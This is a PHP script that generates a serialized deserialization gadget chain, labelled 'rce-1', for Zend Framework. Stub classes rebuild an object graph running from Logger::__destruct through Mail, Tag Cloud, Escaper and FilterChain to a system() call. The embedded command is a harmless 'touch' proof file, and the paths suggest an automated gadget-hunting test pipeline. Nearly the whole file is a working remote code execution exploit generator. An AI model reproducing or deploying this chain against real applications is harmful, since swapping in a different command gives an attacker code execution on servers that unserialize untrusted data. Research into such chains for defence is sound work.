<?php
/**
 * PHP deserialization-chain payload generator
 * project: zendframework  chain: rce-1
 * chain: Zend\Log\Logger::__destruct → Logger::__destruct -> Writer\Mail::shutdown -> getFormattedNumEntriesPerPriority -> Tag\Cloud::__toString -> HtmlCloud::render -> Escaper::escapeHtmlAttr -> preg_replace_callback -> FilterChain::filter → exh/tests/rce-1.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-1.php > payload.ser
 */

namespace Zend\Log {
#[\AllowDynamicProperties]
class Logger {
    public $priorities;
    public $writers;
    public $processors;
    public $writerPlugins;
    public $processorPlugins;
}
}

namespace Zend\Log\Writer {
#[\AllowDynamicProperties]
class Mail {
    public $eventsToMail;
    public $mail;
    public $transport;
    public $numEntriesPerPriority;
    public $subjectPrependText;
    public $filterPlugins;
    public $formatterPlugins;
    public $filters;
    public $formatter;
    public $convertWriteErrorsToExceptions;
    public $errorsToExceptionsConversionLevel;
}
}

namespace Zend\Mail {
#[\AllowDynamicProperties]
class Message {
    public $body;
    public $headers;
    public $encoding;
}
}

namespace Zend\Mail\Transport {
#[\AllowDynamicProperties]
class InMemory {
    public $lastMessage;
}
}

namespace Zend\Tag {
#[\AllowDynamicProperties]
class Cloud {
    public $cloudDecorator;
    public $tagDecorator;
    public $tags;
    public $decorators;
    public $skipOptions;
}
}

namespace Zend\Tag\Cloud\Decorator {
#[\AllowDynamicProperties]
class HtmlCloud {
    public $htmlTags;
    public $separator;
    public $encoding;
    public $escaper;
    public $skipOptions;
}
}

namespace Zend\Escaper {
#[\AllowDynamicProperties]
class Escaper {
    public $encoding;
    public $htmlSpecialCharsFlags;
    public $htmlAttrMatcher;
    public $jsMatcher;
    public $cssMatcher;
    public $supportedEncodings;
}
}

namespace Zend\Filter {
#[\AllowDynamicProperties]
class FilterChain {
    public $filters;
}
}

namespace Zend\Log\Formatter {
#[\AllowDynamicProperties]
class Simple {
    public $format;
    public $dateTimeFormat;
}
}

namespace Zend\Stdlib {
class PriorityQueue implements \Serializable {
    // Serializable stub: serialize() returns embedded data
    public function serialize(): string { return "a:2:{i:0;a:2:{s:4:\"data\";a:2:{i:0;O:14:\"Zend\\Json\\Expr\":1:{s:13:\"\x00*\x00expression\";s:64:\"touch '/data/phpggc-hunt/projects/zendframework/exh/proof/rce-1'\";}i:1;s:10:\"__toString\";}s:8:\"priority\";i:3;}i:1;a:2:{s:4:\"data\";s:6:\"system\";s:8:\"priority\";i:2;}}"; }
    public function unserialize($data): void {}
}

class SplPriorityQueue implements \Serializable {
    // Serializable stub: serialize() returns embedded data
    public function serialize(): string { return "a:0:{}"; }
    public function unserialize($data): void {}
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Zend\\Log\\Logger'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00priorities", "\x00*\x00writers", "\x00*\x00processors", "\x00*\x00writerPlugins", "\x00*\x00processorPlugins"];
setp($v1, "priorities", [0 => "EMERG", 1 => "ALERT", 2 => "CRIT", 3 => "ERR", 4 => "WARN", 5 => "NOTICE", 6 => "INFO", 7 => "DEBUG"]);
$v12 = (new \ReflectionClass('Zend\\Log\\Writer\\Mail'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00*\x00eventsToMail", "\x00*\x00mail", "\x00*\x00transport", "\x00*\x00numEntriesPerPriority", "\x00*\x00subjectPrependText", "\x00*\x00filterPlugins", "\x00*\x00formatterPlugins", "\x00*\x00filters", "\x00*\x00formatter", "\x00*\x00convertWriteErrorsToExceptions", "\x00*\x00errorsToExceptionsConversionLevel"];
setp($v12, "eventsToMail", [0 => "x"]);
$v15 = (new \ReflectionClass('Zend\\Mail\\Message'))->newInstanceWithoutConstructor();
$v15->__props = ["\x00*\x00body", "\x00*\x00headers", "\x00*\x00encoding"];
setp($v15, "body", null);
setp($v15, "headers", null);
setp($v15, "encoding", "ASCII");
setp($v12, "mail", $v15);
$v19 = (new \ReflectionClass('Zend\\Mail\\Transport\\InMemory'))->newInstanceWithoutConstructor();
$v19->__props = ["\x00*\x00lastMessage"];
setp($v19, "lastMessage", null);
setp($v12, "transport", $v19);
$v22 = (new \ReflectionClass('Zend\\Tag\\Cloud'))->newInstanceWithoutConstructor();
$v22->__props = ["\x00*\x00cloudDecorator", "\x00*\x00tagDecorator", "\x00*\x00tags", "\x00*\x00decorators", "\x00*\x00skipOptions"];
setp($v22, "cloudDecorator", null);
$v24 = (new \ReflectionClass('Zend\\Tag\\Cloud\\Decorator\\HtmlCloud'))->newInstanceWithoutConstructor();
$v24->__props = ["\x00*\x00htmlTags", "\x00*\x00separator", "\x00*\x00encoding", "\x00*\x00escaper", "\x00*\x00skipOptions"];
setp($v24, "htmlTags", ["h" => ["a" => "!"]]);
setp($v24, "separator", " ");
setp($v24, "encoding", "UTF-8");
$v30 = (new \ReflectionClass('Zend\\Escaper\\Escaper'))->newInstanceWithoutConstructor();
$v30->__props = ["\x00*\x00encoding", "\x00*\x00htmlSpecialCharsFlags", "\x00*\x00htmlAttrMatcher", "\x00*\x00jsMatcher", "\x00*\x00cssMatcher", "\x00*\x00supportedEncodings"];
setp($v30, "encoding", "utf-8");
setp($v30, "htmlSpecialCharsFlags", 11);
$v34 = (new \ReflectionClass('Zend\\Filter\\FilterChain'))->newInstanceWithoutConstructor();
$v34->__props = ["\x00*\x00filters"];
$v35 = new \Zend\Stdlib\PriorityQueue(); // Serializable stub, data embedded in class definition
setp($v34, "filters", $v35);
setp($v30, "htmlAttrMatcher", [0 => $v34, 1 => "filter"]);
$v37 = [];
$v37[0] = $v30;
$v37[1] = "jsMatcher";
setp($v30, "jsMatcher", $v37);
$v40 = [];
$v40[0] = $v30;
$v40[1] = "cssMatcher";
setp($v30, "cssMatcher", $v40);
setp($v30, "supportedEncodings", [0 => "iso-8859-1", 1 => "iso8859-1", 2 => "iso-8859-5", 3 => "iso8859-5", 4 => "iso-8859-15", 5 => "iso8859-15", 6 => "utf-8", 7 => "cp866", 8 => "ibm866", 9 => "866", 10 => "cp1251", 11 => "windows-1251", 12 => "win-1251", 13 => "1251", 14 => "cp1252", 15 => "windows-1252", 16 => "1252", 17 => "koi8-r", 18 => "koi8-ru", 19 => "koi8r", 20 => "big5", 21 => "950", 22 => "gb2312", 23 => "936", 24 => "big5-hkscs", 25 => "shift_jis", 26 => "sjis", 27 => "sjis-win", 28 => "cp932", 29 => "932", 30 => "euc-jp", 31 => "eucjp", 32 => "eucjp-win", 33 => "macroman"]);
setp($v24, "escaper", $v30);
setp($v24, "skipOptions", [0 => "options", 1 => "config"]);
setp($v22, "tagDecorator", $v24);
setp($v22, "tags", [0 => ""]);
setp($v22, "decorators", null);
setp($v22, "skipOptions", [0 => "options", 1 => "config"]);
setp($v12, "numEntriesPerPriority", [0 => $v22]);
setp($v12, "subjectPrependText", "");
setp($v12, "filterPlugins", null);
setp($v12, "formatterPlugins", null);
setp($v12, "filters", []);
$v91 = (new \ReflectionClass('Zend\\Log\\Formatter\\Simple'))->newInstanceWithoutConstructor();
$v91->__props = ["\x00*\x00format", "\x00*\x00dateTimeFormat"];
setp($v91, "format", "%timestamp% %priorityName% (%priority%): %message% %extra%");
setp($v91, "dateTimeFormat", "c");
setp($v12, "formatter", $v91);
setp($v12, "convertWriteErrorsToExceptions", true);
setp($v12, "errorsToExceptionsConversionLevel", 2);
setp($v1, "writers", [0 => $v12]);
$v96 = new \Zend\Stdlib\SplPriorityQueue(); // Serializable stub, data embedded in class definition
setp($v1, "processors", $v96);
setp($v1, "writerPlugins", null);
setp($v1, "processorPlugins", null);

echo hunt_ws($v1);
}
